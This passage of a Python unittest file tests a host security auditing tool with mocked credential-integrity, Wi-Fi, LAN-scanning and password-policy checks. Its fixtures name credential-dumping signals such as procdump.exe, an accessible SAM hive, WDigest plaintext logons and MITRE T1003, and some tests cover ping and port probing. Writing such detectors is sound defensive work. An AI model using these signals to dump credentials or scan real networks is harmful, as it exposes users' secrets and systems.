        # 1. RSN IE with unrecognized AKM suite (99) falls back to WPA2/WPA3 (RSN), NOT WEP
        rsn_body = (
            struct.pack("<H", 1)
            + b"\x00\x0f\xac\x04"  # group cipher AES-CCMP
            + struct.pack("<H", 1) + b"\x00\x0f\xac\x04"  # pairwise AES-CCMP
            + struct.pack("<H", 1) + b"\x00\x0f\xac\x63"  # unknown AKM 99
            + struct.pack("<H", 0x0080)  # PMF capable
        )
        ie_bytes = bytes([48, len(rsn_body)]) + rsn_body
        auth, cipher, pmf = WifiSecurityAudit._parse_bss_security_from_ies(ie_bytes, 0x0010)
        self.assertEqual(auth, "WPA2/WPA3 (RSN)")
        self.assertEqual(cipher, "AES-CCMP")
        self.assertEqual(pmf, "PMF Capable")

        # Suite-B AKM (11) recognized
        self.assertEqual(WifiSecurityAudit._RSN_AKM_SUITES[11], "WPA3-Enterprise (Suite-B)")

        # Connected-but-location-blocked UX
        rendered = WifiSecurityAudit.format_report({
            "platform": "Windows",
            "status": "ok",
            "view": "current",
            "location_blocked": True,
            "interfaces": [{"description": "Intel Wi-Fi", "state": "Connected"}],
            "current_connections": [],
        })
        self.assertIn("Connected (details restricted", rendered)
        self.assertNotIn("Not currently connected", rendered)

        # 2. TrafficFlow helpers, ETW COPY/seqnum, and polling None raddr guard
        self.assertEqual(TrafficFlowAudit._format_bytes(2048), "2.0KB")
        self.assertEqual(TrafficFlowAudit._service_label("TCP", 55555, 443), "TCP (HTTPS)")

        payload = struct.pack(
            "<II4s4sHHI",
            1234, 512, socket.inet_aton("93.184.216.34"), socket.inet_aton("192.168.1.10"),
            443, 55555, 987654321,
        )
        parsed = _EtwNetworkCapture.parse_user_data(18, payload)
        self.assertEqual(parsed["event_id"], 18)
        self.assertEqual(parsed["ip_ver"], "IPv4")
        self.assertEqual(parsed["action"], "COPY")
        self.assertEqual(parsed["seqnum"], 987654321)

        # Polling with raddr=None on non-LISTEN TCP socket must not raise TypeError
        tf = TrafficFlowAudit(interval=0.01)
        tf.system = "Linux"
        fake_conn = types.SimpleNamespace(
            type=socket.SOCK_STREAM,
            laddr=types.SimpleNamespace(ip="192.168.1.10", port=50000),
            raddr=None,
            status="SYN_SENT",
            pid=42,
        )
        with (
            patch.object(tf, "_get_default_interface_and_ip", return_value=("eth0", "192.168.1.10")),
            patch("psutil.net_connections", return_value=[fake_conn]),
            patch.object(tf, "_get_process_meta", return_value=("curl", "/usr/bin/curl")),
        ):
            rep = tf.audit(duration=0.02)
        self.assertEqual(rep["flow_count"], 1)
        self.assertEqual(rep["flows"][0]["direction"], "LOCAL")


class TestCredentialIntegrityAudit(unittest.TestCase):
    def test_windows_protected_and_at_risk_paths_and_summary(self):
        from secuditor.credential_integrity import CredentialIntegrityAudit
        from secuditor.summary_report import build_summary_report

        audit = CredentialIntegrityAudit()
        audit.system = "Windows"

        # 1. Protected Windows host
        with (
            patch.object(audit, "check_cached_credentials", return_value={
                "Domain Logon Cache Policy": "N/A (Workgroup host)",
                "Kerberos Ticket Cache": "Not present (0 tickets)",
                "Windows Vault": "Not present (0 entries)",
            }),
            patch.object(audit, "check_lsass_integrity", return_value={
                "Path": r"C:\Windows\System32\lsass.exe",
                "SHA256": "a" * 64,
                "WDigest": "WDigest key not present (safe)",
            }),
            patch.object(audit, "check_lsass_signature", return_value="Valid"),
            patch.object(audit, "check_lsa_protection", return_value="Enabled (Protected Process Light)"),
            patch.object(audit, "check_hive_access", return_value={
                r"C:\Windows\System32\config\SAM": "Protected (SYSTEM only)",
                r"C:\Windows\System32\config\SECURITY": "Protected (SYSTEM only)",
            }),
            patch.object(audit, "check_credential_manager", return_value="No stored credentials detected"),
        ):
            res = audit.audit()

        self.assertEqual(res["summary"]["status"], "Protected")
        self.assertEqual(res["summary"]["warnings"], [])
        self.assertNotIn("Credential Guard", res["checks"])
        rendered = CredentialIntegrityAudit.format_report(res)
        self.assertNotIn("Credential Guard:", rendered)
        self.assertIn("LSA Protection (RunAsPPL):", rendered)
        self.assertIn("Overall Status: Protected", rendered)

        summary = build_summary_report({"credential_integrity": res})
        by_elem = {r["element"]: r for r in summary["rows"]}
        self.assertNotIn("Credential Guard", by_elem)
        self.assertEqual(by_elem["Credential Integrity"]["result"], "Pass")
        self.assertEqual(by_elem["Credential Integrity"]["status"], "Enforced")

        # 2. At-Risk Windows host (WDigest enabled, RunAsPPL disabled, Accessible SAM, dumper running)
        with (
            patch.object(audit, "check_cached_credentials", return_value={
                "Domain Logon Cache Policy": "Enabled (10 default; Domain host)",
                "Kerberos Ticket Cache": "Present (2 tickets)",
                "Windows Vault": "Present (1 entry: 1 Windows)",
            }),
            patch.object(audit, "check_lsass_integrity", return_value={
                "Path": r"C:\Windows\System32\lsass.exe",
                "SHA256": "b" * 64,
                "WDigest": "WDigest plaintext logon enabled (INSECURE)",
                "Suspicious Processes": ["procdump.exe"],
            }),
            patch.object(audit, "check_lsass_signature", return_value="Invalid"),
            patch.object(audit, "check_lsa_protection", return_value="Disabled (RunAsPPL key not found)"),
            patch.object(audit, "check_hive_access", return_value={
                r"C:\Windows\System32\config\SAM": "Accessible",
                r"C:\Windows\System32\config\SECURITY": "Protected (SYSTEM only)",
            }),
            patch.object(audit, "check_credential_manager", return_value="2 stored credentials detected"),
        ):
            risky = audit.audit()

        self.assertEqual(risky["summary"]["status"], "At Risk")
        self.assertGreaterEqual(len(risky["summary"]["warnings"]), 4)
        rendered_risky = CredentialIntegrityAudit.format_report(risky)
        self.assertIn("[!] Disabled", rendered_risky)
        self.assertIn("[!] Accessible", rendered_risky)
        self.assertIn("[!] procdump.exe", rendered_risky)

        summary_risky = build_summary_report({"credential_integrity": risky})
        by_elem_r = {r["element"]: r for r in summary_risky["rows"]}
        self.assertNotIn("Credential Guard", by_elem_r)
        self.assertEqual(by_elem_r["Credential Integrity"]["result"], "Fail")
        self.assertEqual(by_elem_r["Credential Integrity"]["mitre"], "T1003 (Credential Dumping)")

    def test_windows_helper_parsing_cmdkey_klist_and_vault(self):
        from secuditor.credential_integrity import CredentialIntegrityAudit

        audit = CredentialIntegrityAudit()
        audit.system = "Windows"

        with patch(
            "secuditor.credential_integrity.run_command_result",
            return_value=(0, "    Target: LegacyGeneric:target=foo\n    Target: Domain:target=bar\n", ""),
        ):
            self.assertEqual(audit.check_credential_manager(), "2 stored credentials detected")

        def fake_cmd(args, timeout=5.0):
            if args[0] == "klist":
                return (0, "Cached Tickets: (3)\n#0> Client: user\n", "")
            if args[0] == "vaultcmd" and "Windows Credentials" in args[1]:
                return (0, "Resource: https://a\nResource: https://b\n", "")
            if args[0] == "vaultcmd" and "Web Credentials" in args[1]:
                return (0, "Resource: https://c\n", "")
            return (1, "", "")

        with (
            patch.object(audit, "_get_windows_domain_scope", return_value=("Domain", "Domain host")),
            patch("secuditor.credential_integrity.is_domain_controller", return_value=False),
            patch("secuditor.credential_integrity.read_registry_value", return_value="2"),
            patch("secuditor.credential_integrity.run_command_result", side_effect=fake_cmd),
        ):
            cached = audit.check_cached_credentials()

        self.assertEqual(cached["Domain Logon Cache Policy"], "Enabled (2 allowed; Domain host)")
        self.assertEqual(cached["Kerberos Ticket Cache"], "Present (3 tickets)")
        self.assertEqual(cached["Windows Vault"], "Present (3 entries: 2 Windows, 1 Web)")

        # Verify native Authenticode status dict mapping ("Valid" / "NotSigned" / "Unavailable")
        with (
            patch("os.path.isfile", return_value=True),
            patch(
                "secuditor.credential_integrity.verify_authenticode_native",
                side_effect=[
                    {"status": "Valid", "status_code": 0, "signer": "Microsoft Windows Publisher"},
                    {"status": "NotSigned", "status_code": 1},
                    {"status": "Unavailable", "status_code": None},
                ],
            ),
        ):
            self.assertEqual(audit.check_lsass_signature(), "Valid")
            self.assertEqual(audit.check_lsass_signature(), "Invalid")
            self.assertEqual(audit.check_lsass_signature(), "Unknown")

    def test_linux_and_macos_credential_integrity_and_summary(self):
        from secuditor.credential_integrity import CredentialIntegrityAudit
        from secuditor.summary_report import build_summary_report

        # Linux: exposed shadow + ptrace_scope=0 -> At Risk
        lin = CredentialIntegrityAudit()
        lin.system = "Linux"
        with (
            patch.object(lin, "check_linux_shadow_files", return_value={
                "/etc/shadow": "Exposed (world-accessible, 0644)",
                "/etc/gshadow": "Protected (0640, root)",
            }),
            patch.object(lin, "check_linux_ptrace_scope", return_value="Unrestricted (Level 0 - any user process can ptrace)"),
            patch.object(lin, "check_linux_sssd_cache", return_value="N/A (SSSD not configured)"),
            patch.object(lin, "_query_posix_klist", return_value="Not present (0 tickets)"),
            patch.object(lin, "_query_ssh_agent_keys", return_value="Not active (no SSH agent)"),
            patch.object(lin, "_check_dumper_processes", return_value=[]),
        ):
            lin_res = lin.audit()

        self.assertEqual(lin_res["summary"]["status"], "At Risk")
        lin_sum = build_summary_report({"credential_integrity": lin_res})
        lin_row = {r["element"]: r for r in lin_sum["rows"]}["Credential Integrity"]
        self.assertEqual(lin_row["result"], "Fail")
        self.assertEqual(lin_row["reference"], "Shadow & ptrace")

        # macOS: protected dslocal + SIP Enabled + Keychain lock-on-sleep -> Protected
        mac = CredentialIntegrityAudit()
        mac.system = "Darwin"
        with (
            patch.object(mac, "check_macos_credential_store", return_value={
                "/var/db/dslocal/nodes/Default/users": "Protected (root only)",
            }),
            patch.object(mac, "check_macos_keychain_lock", return_value="Enabled (timeout 300s, lock-on-sleep)"),
            patch.object(mac, "check_macos_sip", return_value="Enabled"),
            patch.object(mac, "_query_posix_klist", return_value="Not present (0 tickets)"),
            patch.object(mac, "_query_ssh_agent_keys", return_value="Present (1 key)"),
            patch.object(mac, "_check_dumper_processes", return_value=[]),
        ):
            mac_res = mac.audit()

        self.assertEqual(mac_res["summary"]["status"], "Protected")
        mac_sum = build_summary_report({"credential_integrity": mac_res})
        mac_row = {r["element"]: r for r in mac_sum["rows"]}["Credential Integrity"]
        self.assertEqual(mac_row["result"], "Pass")
        self.assertEqual(mac_row["reference"], "Keychain & SIP")

        # macOS keychain metadata parser (never reads secrets)
        with (
            patch("shutil.which", return_value="/usr/bin/security"),
            patch(
                "secuditor.credential_integrity.run_command_result",
                return_value=(0, "", "Keychain \"login.keychain-db\" lock-on-sleep timeout=600s\n"),
            ),
        ):
            self.assertEqual(mac.check_macos_keychain_lock(), "Enabled (timeout 600s, lock-on-sleep)")


class TestLanScannerAudit(unittest.TestCase):
    def test_cross_platform_arp_gateway_ping_and_oui_lookup(self):
        from secuditor.lan_scanner import LanScannerAudit

        scanner = LanScannerAudit()

        # 1. Offline OUI vendor resolution (built-in, extra LAN OUIs, virtual/local-admin bit)
        self.assertEqual(scanner._lookup_vendor("00:09:0f:11:22:33"), "Fortinet")
        self.assertEqual(scanner._lookup_vendor("b8:27:eb:aa:bb:cc"), "Raspberry Pi")
        self.assertEqual(scanner._lookup_vendor("02:aa:bb:cc:dd:ee"), "Virtual/Software MAC")

        # 2. macOS zero-trimmed ARP MAC normalization
        scanner.system = "Darwin"
        with patch(
            "secuditor.lan_scanner.run_command",
            return_value="? (192.168.1.1) at 0:9:f:1:2:3 on en0 ifscope [ethernet]\n",
        ):
            mac_arp = scanner._parse_arp_table()
        self.assertEqual(mac_arp, {"192.168.1.1": "00:09:0f:01:02:03"})

        # 3. macOS default gateway parsing (`route -n get -inet default`)
        with patch(
            "secuditor.lan_scanner.run_command",
            return_value="   route to: default\n    gateway: 192.168.1.1\n  interface: en0\n",
        ):
            mac_gws = scanner.get_ipv4_default_gateways()
        self.assertEqual([g["gateway"] for g in mac_gws], ["192.168.1.1"])

        # 4. Linux `ip neigh` ARP parsing
        scanner.system = "Linux"
        with (
            patch("shutil.which", return_value="/usr/sbin/ip"),
            patch(
                "secuditor.lan_scanner.run_command",
                return_value="10.0.0.1 dev eth0 lladdr b8:27:eb:11:22:33 REACHABLE\n",
            ),
            patch("builtins.open", side_effect=OSError("no proc")),
        ):
            lin_arp = scanner._parse_arp_table()
        self.assertEqual(lin_arp, {"10.0.0.1": "b8:27:eb:11:22:33"})

        # 5. Ping flag selection on macOS (`-t 1`) and Windows unreachable rejection
        scanner.system = "Darwin"
        with patch(
            "secuditor.lan_scanner.run_command_result",
            return_value=(0, "64 bytes from 192.168.1.1: icmp_seq=0 ttl=64 time=1.2 ms\n", ""),
        ) as mock_ping:
            self.assertTrue(scanner._ping("192.168.1.1"))
            self.assertEqual(mock_ping.call_args[0][0], ["ping", "-c", "1", "-t", "1", "192.168.1.1"])

        scanner.system = "Windows"
        with patch(
            "secuditor.lan_scanner.run_command_result",
            return_value=(0, "Reply from 192.168.1.10: Destination host unreachable.\n", ""),
        ):
            self.assertFalse(scanner._ping("192.168.1.99"))

    def test_target_resolution_clamping_vpn_fallback_and_mocked_audit(self):
        import ipaddress
        from secuditor.lan_scanner import LanScannerAudit

        scanner = LanScannerAudit()
        scanner.system = "Linux"

        # 1. Oversized explicit subnet (> 512 hosts) raises ValueError
        with self.assertRaises(ValueError):
            scanner.resolve_scan_target(explicit_subnet="10.0.0.0/16")

        # 2. Automatic oversized /16 subnet clamps to /24 around local IP
        fake_addr = types.SimpleNamespace
        addrs = {
            "wg0": [fake_addr(family=socket.AF_INET, address="10.200.0.2", netmask="255.255.255.255")],
            "eth0": [fake_addr(family=socket.AF_INET, address="10.10.5.42", netmask="255.255.0.0")],
        }
        stats = {
            "wg0": types.SimpleNamespace(isup=True),
            "eth0": types.SimpleNamespace(isup=True),
        }
        with (
            patch("psutil.net_if_addrs", return_value=addrs),
            patch("psutil.net_if_stats", return_value=stats),
            patch.object(scanner, "_get_default_interface_and_ip", return_value=("wg0", "10.200.0.2")),
            patch.object(scanner, "get_ipv4_default_gateways", return_value=[{"gateway": "10.10.5.1", "interface_ip": "10.10.5.42", "metric": 10}]),
            patch("secuditor.lan_scanner.GatewayDiscoveryAudit.detect_vpn", return_value={"status": "Active"}),
        ):
            target = scanner.resolve_scan_target()

        self.assertTrue(target["vpn_active"])
        self.assertTrue(target["fell_back_iface"])
        self.assertEqual(target["interface"], "eth0")
        self.assertEqual(str(target["subnet"]), "10.10.5.0/24")
        self.assertIn("10.10.5.1", target["extra_ips"])

        # 3. End-to-end mocked discovery (live host + ARP-only firewalled host + formatter)
        subnet_small = ipaddress.IPv4Network("192.168.50.0/30")  # hosts .1 and .2
        with (
            patch.object(scanner, "resolve_scan_target", return_value={
                "interface": "eth0",
                "local_ip": "192.168.50.10",
                "mac": "00:11:22:33:44:55",
                "subnet": subnet_small,
                "extra_ips": [],
                "gw_ips": ["192.168.50.1"],
                "vpn_active": False,
                "fell_back_iface": False,
                "apipa": False,
                "warnings": [],
            }),
            patch.object(scanner, "_parse_arp_table", return_value={
                "192.168.50.1": "00:09:0f:11:22:33",
                "192.168.50.2": "b8:27:eb:44:55:66",
            }),
            patch.object(scanner, "_ping", side_effect=lambda ip, timeout_ms=300: ip == "192.168.50.1"),
            patch.object(scanner, "_scan_ports", return_value=[80, 443]),
            patch("socket.socket") as mock_sock_cls,
        ):
            mock_sock_cls.return_value.__enter__.return_value.connect_ex.return_value = 1
            res = scanner.audit(ports=[80, 443], protocols=["TCP"])

        self.assertEqual(res["device_count"], 2)
        by_ip = {d["ip"]: d for d in res["devices"]}
        self.assertTrue(by_ip["192.168.50.1"]["alive"])
        self.assertEqual(by_ip["192.168.50.1"]["vendor"], "Fortinet")
        self.assertEqual(by_ip["192.168.50.1"]["open_ports"], [80, 443])
        self.assertFalse(by_ip["192.168.50.2"]["alive"])
        self.assertEqual(by_ip["192.168.50.2"]["vendor"], "Raspberry Pi")
        text_report = LanScannerAudit.format_report(res)
        self.assertIn("192.168.50.1", text_report)
        self.assertIn("Fortinet", text_report)
        self.assertIn("Found 2 device(s)", text_report)


class TestCrossPlatformCompatibilityFixes(unittest.TestCase):
    def test_lan_vpn_string_handling_and_utils_posix_sbin(self):
        from secuditor.lan_scanner import LanScannerAudit
        import secuditor._utils as utils_mod

        # 1. LanScanner handles string return from GatewayDiscoveryAudit.detect_vpn()
        scanner = LanScannerAudit()
        scanner.system = "Linux"
        fake_addr = types.SimpleNamespace
        addrs = {
            "eth0": [fake_addr(family=socket.AF_INET, address="192.168.10.20", netmask="255.255.255.0")],
        }
        stats = {"eth0": types.SimpleNamespace(isup=True)}
        with (
            patch("psutil.net_if_addrs", return_value=addrs),
            patch("psutil.net_if_stats", return_value=stats),
            patch.object(scanner, "_get_default_interface_and_ip", return_value=("eth0", "192.168.10.20")),
            patch.object(scanner, "get_ipv4_default_gateways", return_value=[{"gateway": "192.168.10.1", "interface_ip": "192.168.10.20", "metric": 10}]),
            patch("secuditor.lan_scanner.GatewayDiscoveryAudit.detect_vpn", return_value="Enabled (WireGuard)"),
        ):
            target = scanner.resolve_scan_target()
        self.assertTrue(target["vpn_active"])
        self.assertIn("192.168.10.1", target["extra_ips"])

        # 2. _safe_subproc_env appends /usr/sbin and /sbin on non-Windows
        with (
            patch.object(utils_mod, "_IS_WINDOWS", False),
            patch.dict(os.environ, {"PATH": "/usr/local/bin:/usr/bin:/bin"}, clear=False),
            patch("os.path.isabs", side_effect=lambda p: p.startswith("/")),
        ):
            env = utils_mod._safe_subproc_env()
        parts = env["PATH"].split(os.pathsep)
        self.assertIn("/usr/sbin", parts)
        self.assertIn("/sbin", parts)

    def test_credential_unknown_sig_and_partial_sip(self):
        from secuditor.credential_integrity import CredentialIntegrityAudit

        audit = CredentialIntegrityAudit()
        audit.system = "Windows"

        # verify_authenticode_native returning "Unknown" must map to "Unknown", not "Invalid"
        with (
            patch("os.path.isfile", return_value=True),
            patch(
                "secuditor.credential_integrity.verify_authenticode_native",
                return_value={"status": "Unknown", "status_code": None},
            ),
        ):
            self.assertEqual(audit.check_lsass_signature(), "Unknown")

        # macOS partial/custom SIP ("enabled (Custom Configuration)" + "disabled") -> Disabled
        audit.system = "Darwin"
        with (
            patch("shutil.which", return_value="/usr/bin/csrutil"),
            patch(
                "secuditor.credential_integrity.run_command_result",
                return_value=(
                    0,
                    "System Integrity Protection status: enabled (Custom Configuration).\n"
                    "Apple Internal: disabled\nKext Signing: disabled\n",
                    "",
                ),
            ),
        ):
            self.assertEqual(audit.check_macos_sip(), "Disabled")

    def test_endpoint_selinux_fallback_macos_screenlock_and_domain_sss(self):
        from secuditor.domain_settings import DomainSettingsAudit
        from secuditor.endpoint_security import SecuritySettingsAudit

        # 1. Linux: AppArmor sysfs = "N" still checks SELinux
        ep = SecuritySettingsAudit()
        ep.system = "Linux"

        def fake_isfile(path):
            return path in ("/sys/module/apparmor/parameters/enabled", "/sys/fs/selinux/enforce")

        def fake_open(path, *args, **kwargs):
            if path == "/sys/module/apparmor/parameters/enabled":
                return io.StringIO("N\n")
            if path == "/sys/fs/selinux/enforce":
                return io.StringIO("1\n")
            raise OSError("not found")

        with (
            patch("os.path.isfile", side_effect=fake_isfile),
            patch("builtins.open", side_effect=fake_open),
            patch("shutil.which", return_value=None),
            patch("psutil.process_iter", return_value=[]),
            patch.object(ep, "_run", return_value=None),
        ):
            lin_checks = ep._linux_audit()
        self.assertEqual(lin_checks["Mandatory Access Control"], "SELinux (Enforcing)")

        # 2. macOS: sysadminctl -screenLock status + partial SIP
        ep.system = "Darwin"

        def fake_cmd_res(cmd, timeout=8.0):
            if cmd[0] == "sysadminctl":
                return (0, "", "2026-01-01 sysadminctl: screenLock is immediate\n")
            if cmd[0] == "spctl":
                return (0, "assessments enabled\n", "")
            if cmd[0] == "tmutil":
                return (1, "", "No destinations configured.\n")
            return None

        with (
            patch("secuditor.endpoint_security.run_command_result", side_effect=fake_cmd_res),
            patch.object(ep, "_run", side_effect=lambda c: "enabled (Custom Configuration)\nKext Signing: disabled" if c[0] == "csrutil" else None),
            patch("psutil.process_iter", return_value=[]),
        ):
            mac_checks = ep._macos_audit()
        self.assertEqual(mac_checks["Auto Screen Lock"], "Enabled")
        self.assertEqual(mac_checks["System Integrity Protection"], "Disabled")

        # 3. Linux nsswitch.conf with "sss" -> SSSD only when active NSS pipe exists
        with (
            patch("builtins.open", return_value=io.StringIO("passwd: files sss\ngroup: files sss\n")),
            patch("os.path.exists", side_effect=lambda p: p == "/var/lib/sss/pipes/nss"),
        ):
            self.assertEqual(DomainSettingsAudit._linux_nsswitch_directory(), "SSSD")

    def test_sensitive_paths_posix_defaults_and_parent_confinement(self):
        from secuditor.sensitive_paths import SensitivePathsAudit

        # 1. /etc/shadow 0640 root -> Protected / Low
        with patch("os.lstat", return_value=types.SimpleNamespace(st_mode=0o100640, st_uid=0)):
            lvl, lbl = SensitivePathsAudit._inspect_posix_permissions("/etc/shadow")
        self.assertEqual((lvl, lbl), ("private", "Protected"))
        risk, _, _ = SensitivePathsAudit._classify_file("/etc/shadow", lvl, lbl)
        self.assertEqual(risk, "Low")

        # 2. ~/Library/Keychains/login.keychain-db 0644 inside 0700 ~/Library -> parent-restricted
        def fake_lstat(p):
            p_norm = p.replace("\\", "/")
            if p_norm.endswith("login.keychain-db"):
                return types.SimpleNamespace(st_mode=0o100644, st_uid=501)
            if p_norm.endswith("/Library"):
                return types.SimpleNamespace(st_mode=0o040700, st_uid=501)
            return types.SimpleNamespace(st_mode=0o040755, st_uid=501)

        with patch("os.lstat", side_effect=fake_lstat):
            lvl_k, lbl_k = SensitivePathsAudit._inspect_posix_permissions(
                "/Users/alice/Library/Keychains/login.keychain-db"
            )
        self.assertEqual(lvl_k, "private")
        self.assertIn("parent-restricted", lbl_k)
        risk_k, _, _ = SensitivePathsAudit._classify_file(
            "/Users/alice/Library/Keychains/login.keychain-db", lvl_k, lbl_k
        )
        self.assertEqual(risk_k, "Low")

    def test_system_releaseid_gpu_vendor_quarantine_and_symlinked_app(self):
        import contextlib
        import json
        import tempfile
        from secuditor.installed_apps import InstalledAppsAudit
        from secuditor.suspicious_processes import SuspiciousProcessesAudit
        from secuditor.system_settings import SystemSettingsAudit

        # 1. Windows Server 2016/2019 ReleaseId fallback
        ss = SystemSettingsAudit()
        ss.system = "Windows"
        reg_vals = {
            "ProductName": "Windows Server 2019 Standard",
            "EditionID": "ServerStandard",
            "DisplayVersion": None,
            "ReleaseId": "1809",
            "CurrentBuildNumber": "17763",
        }
        with patch("secuditor.system_settings.read_registry_value", side_effect=lambda r, p, n: reg_vals.get(n)):
            self.assertEqual(ss._windows_os_name(), "Windows Server 2019 Standard (1809)")

        # 2. Apple Silicon sppci_vendor_Apple cleanup
        ss.system = "Darwin"
        sp_json = json.dumps({
            "SPHardwareDataType": [{"system_firmware_version": "iBoot-10151"}],
            "SPDisplaysDataType": [{"sppci_vendor": "sppci_vendor_Apple", "sppci_model": "Apple M3"}],
            "SPMemoryDataType": [],
        })
        with patch.object(ss, "_run", return_value=sp_json):
            hw = ss._hardware_details()
        self.assertEqual(hw["gpu_manufacturer"], "Apple")

        # 3. macOS quarantine fallback via `xattr -p` when os.getxattr is absent
        with (
            patch("shutil.which", return_value="/usr/bin/xattr"),
            patch("secuditor.suspicious_processes.run_command_result", return_value=(0, "0081;65a0;Safari;", "")),
        ):
            if not hasattr(os, "getxattr"):
                self.assertTrue(SuspiciousProcessesAudit._macos_has_quarantine("/tmp/test.bin"))
        self.assertIn("/System/Volumes/Preboot/Cryptexes", SuspiciousProcessesAudit._POSIX_SYSTEM_PREFIXES)

        # 4. macOS InstalledApps follows symlinked .app bundles (without infinite loops)
        with tempfile.TemporaryDirectory() as tmpdir:
            real_app = os.path.join(tmpdir, "RealSafari.app")
            os.makedirs(os.path.join(real_app, "Contents"), exist_ok=True)
            with open(os.path.join(real_app, "Contents", "Info.plist"), "wb") as fh:
                import plistlib
                plistlib.dump({"CFBundleDisplayName": "Safari", "CFBundleShortVersionString": "18.0"}, fh)

            # Verify code scans directory entries with follow_symlinks=True
            apps_audit = InstalledAppsAudit()
            apps_audit.system = "Darwin"
            fake_entry = types.SimpleNamespace(
                name="Safari.app",
                path=real_app,
                is_dir=lambda follow_symlinks=True: bool(follow_symlinks),
            )
            class _FakeScandir:
                def __init__(self, items):
                    self._items = items

                def __enter__(self):
                    return self

                def __exit__(self, *exc):
                    return False

                def __iter__(self):
                    return iter(self._items)

            with (
                patch("os.path.isdir", side_effect=lambda p: p == "/Applications"),
                patch("os.scandir", side_effect=lambda p: _FakeScandir([fake_entry])),
            ):
                found = apps_audit._macos_apps()
            self.assertEqual(len(found), 1)
            self.assertEqual(found[0]["name"], "Safari")

    def test_password_policy_macos_xml_and_linux_pwhistory_tally2(self):
        import plistlib
        from secuditor.password_policy import PasswordPolicyAudit

        # 1. macOS pwpolicy -getaccountpolicies XML parsing
        plist_xml = plistlib.dumps({
            "policyCategoryPasswordContent": [
                {
                    "policyIdentifier": "minLength",
                    "policyParameters": {"minimumLength": 12, "minimumNumericCharacters": 1},
                    "policyContent": "policyAttributePassword matches '.{12,}'",
                }
            ],
            "policyCategoryAuthentication": [
                {
                    "policyIdentifier": "lockout",
                    "policyParameters": {
                        "policyAttributeMaximumFailedAuthentications": 5,
                        "policyAttributeAutoEnableInSeconds": 900,
                    },
                }
            ],
            "policyCategoryPasswordChange": [
                {
                    "policyIdentifier": "historyAndAge",
                    "policyParameters": {
                        "policyAttributePasswordHistoryDepth": 10,
                        "policyAttributeExpiresEveryNDays": 90,
                    },
                }
            ],
        }).decode("utf-8")

        mac_pp = PasswordPolicyAudit()
        mac_pp.system = "Darwin"
        with (
            patch.object(
                mac_pp,
                "_run",
                side_effect=lambda cmd: (
                    f"Getting global account policies\n{plist_xml}"
                    if "-getaccountpolicies" in cmd
                    else None
                ),
            ),
            patch("shutil.which", return_value=None),
        ):
            rep = mac_pp.audit()

        self.assertEqual(rep["settings"]["minimum_length"]["value"], 12)
        self.assertEqual(rep["settings"]["complexity"]["value"], True)
        self.assertEqual(rep["settings"]["lockout_threshold"]["value"], 5)
        self.assertEqual(rep["settings"]["lockout_duration_minutes"]["value"], 15.0)
        self.assertEqual(rep["settings"]["password_history"]["value"], 10)
        self.assertEqual(rep["settings"]["maximum_age_days"]["value"], 90)

        # 2. Linux pam_pwhistory & pam_tally2 parsing
        lin_pp = PasswordPolicyAudit()
        lin_pp.system = "Linux"

        def fake_open(path, *args, **kwargs):
            if path == "/etc/login.defs":
                return io.StringIO("PASS_MAX_DAYS 90\n")
            if path == "/etc/pam.d/common-password":
                return io.StringIO("password requisite pam_pwhistory.so remember=6\n")
            if path == "/etc/pam.d/common-auth":
                return io.StringIO("auth required pam_tally2.so deny=5 unlock_time=600\n")
            raise OSError("missing")

        with (
            patch("builtins.open", side_effect=fake_open),
            patch("glob.glob", return_value=[]),
            patch.object(lin_pp, "_run", return_value=None),
        ):
            lrep = lin_pp.audit()
        self.assertEqual(lrep["settings"]["password_history"]["value"], 6)
        self.assertEqual(lrep["settings"]["lockout_threshold"]["value"], 5)
        self.assertEqual(lrep["settings"]["lockout_duration_minutes"]["value"], 10.0)

    def test_macos_netstat_proxy_restricted_traffic_exit_hlim_ssl_and_summary(self):
        import psutil
        from secuditor.gateway_discovery import GatewayDiscoveryAudit
        from secuditor.remote_access import RemoteAccessAudit
        from secuditor.ssl_interception import SSLInterceptionAudit
        from secuditor.summary_report import build_summary_report
        from secuditor.suspicious_proxy import SuspiciousProxyAudit
        from secuditor.traffic_flow import TrafficFlowAudit

        # 1. RemoteAccess: macOS non-root netstat fallback
        netstat_tcp = (
            "Proto Recv-Q Send-Q  Local Address          Foreign Address        (state)\n"
            "tcp4       0      0  *.22                   *.*                    LISTEN\n"
            "tcp4       0      0  127.0.0.1.631          *.*                    LISTEN\n"
        )
        with (
            patch("psutil.net_connections", side_effect=psutil.AccessDenied(pid=0)),
            patch("platform.system", return_value="Darwin"),
            patch("secuditor.remote_access.run_command", side_effect=lambda cmd, timeout=5.0: netstat_tcp if "tcp" in cmd else ""),
        ):
            tcp_map, _ = RemoteAccessAudit._listening_ports_and_addrs()
        self.assertIn(22, tcp_map)
        self.assertIn(631, tcp_map)
        self.assertTrue(RemoteAccessAudit._is_loopback_only(tcp_map[631]))

        # 2. SuspiciousProxy: macOS non-root AccessDenied does NOT false-flag localhost proxy as Unowned
        prx = SuspiciousProxyAudit()
        prx.system = "Darwin"
        with patch("psutil.net_connections", side_effect=psutil.AccessDenied(pid=0)):
            info = prx._find_listener_for_port(8080, "127.0.0.1")
        self.assertTrue(info["restricted"])

        # 3. TrafficFlow: macOS non-root AccessDenied breaks immediately (doesn't sleep duration)
        tf = TrafficFlowAudit(interval=0.5)
        tf.system = "Darwin"
        with (
            patch.object(tf, "_get_default_interface_and_ip", return_value=("en0", "192.168.1.5")),
            patch("psutil.net_connections", side_effect=psutil.AccessDenied(pid=0)),
        ):
            t_res = tf.audit(duration=5.0)
        self.assertLess(t_res["elapsed_seconds"], 1.5)
        self.assertTrue(any("restricted" in lim.lower() for lim in t_res["limitations"]))

        # 4. GatewayDiscovery: macOS ping6 hlim=64 fallback
        gw = GatewayDiscoveryAudit()
        self.assertEqual(
            gw.lookup_vendor(None, ping_reply="16 bytes from fe80::1, icmp_seq=0 hlim=64 time=1.0 ms"),
            "Likely Linux/Unix device",
        )

        # 5. SSLInterception: macOS Keychain verification via `security verify-cert`
        with (
            patch("platform.system", return_value="Darwin"),
            patch("shutil.which", return_value="/usr/bin/security"),
            patch("ssl.DER_cert_to_PEM_cert", return_value="-----BEGIN CERTIFICATE-----\nAA==\n-----END CERTIFICATE-----\n"),
            patch("secuditor.ssl_interception.run_command_result", return_value=(0, "OK", "")),
        ):
            self.assertTrue(SSLInterceptionAudit._verify_macos_keychain_trust(b"\x30\x00", "www.google.com"))

        # 6. SummaryReport: Windows Server System Restore reports N/A from results dict even on non-Windows
        with patch("sys.platform", "linux"):
            srv_sum = build_summary_report({
                "system_settings": {"system": {"platform": "Windows", "os_name": "Windows Server 2022 Standard"}},
                "endpoint_security": {"platform": "Windows", "checks": {"System Restore": "Disabled"}},
